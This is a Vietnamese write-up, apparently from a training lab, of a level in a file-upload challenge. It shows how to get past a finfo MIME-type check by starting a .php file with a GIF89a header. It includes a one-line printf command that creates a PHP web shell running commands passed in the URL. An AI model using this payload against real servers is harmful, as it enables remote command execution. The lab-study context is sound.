Level 6 kiểm tra Mime thật của file và chỉ cho phép `image/jpeg, image/png, image/gif`.

<img width="2342" height="1645" alt="image" src="https://github.com/user-attachments/assets/4385cf71-bebb-420a-bb4c-5264d2617497" />

Phân biệt với level 5:

Mặc dù cả hai đều "chỉ nhìn phần đầu file", nhưng nguồn dữ liệu và cơ chế khác nhau:

<img width="777" height="260" alt="image" src="https://github.com/user-attachments/assets/b982f454-1c3c-487f-89d3-67e37b3a47c7" />

Có 2 hướng nghĩ tới là : 

## Cách 1: sửa `.htaccess` trong source code

-> Build lại -> up jpeg hợp lệ có chèn php vào cuối (finfo đọc magic bytes đầu file → image/jpeg → qua kiểm tra.)

=)))) 

Cách này sửa source gốc -> Next

## Cách 2: bypass finfo 

Đầu tiên ta phải hiểu về cơ chế của nó chặn như nào dựa vào đâu: `finfo_open(FILEINFO_MIME_TYPE)` chỉ đọc magic bytes ở đầu file (và một số cấu trúc header) để đoán MIME type. Nó không quét toàn bộ nội dung file

Nếu file có đuôi `.php` và nội dung bắt đầu bằng magic bytes ảnh, finfo có thể vẫn nhận ra là image/ipeg, nhưng Apache vẫn thực thi vì đuôi `.php`

Tên file .php với nội dung GIF89a<?php ... ?> thường bị finfo nhận là image/gif nếu đủ cấu trúc GIF hợp lệ. Ta thử:

```bash
printf 'GIF89a;<?php system($_GET["cmd"]); ?>' > shell.php
```
hoặc dùng ảnh GIF thật rồi append PHP, đổi tên thành `shell.php`

**Bypass thành công:**

`finfo` nhận diện thành công nhờ header `GIF89A` nên cho phép upload + File có đuôi `.php` nên Apache đã đẩy vào PHP handler và thực thi code PHP bên trong.

<img width="2350" height="920" alt="image" src="https://github.com/user-attachments/assets/2261f686-5216-4199-a5d3-5c07965923be" />

Và tiếp làm như bình thường

<img width="2652" height="1057" alt="image" src="https://github.com/user-attachments/assets/5fc5c357-3108-46ab-ace4-7e1749d61b7d" />


<img width="2002" height="805" alt="image" src="https://github.com/user-attachments/assets/b00d9345-3aeb-49d1-bbd6-76a9e0b038af" />

Đến đây tôi nghĩ là dopamin đã lên cực cao

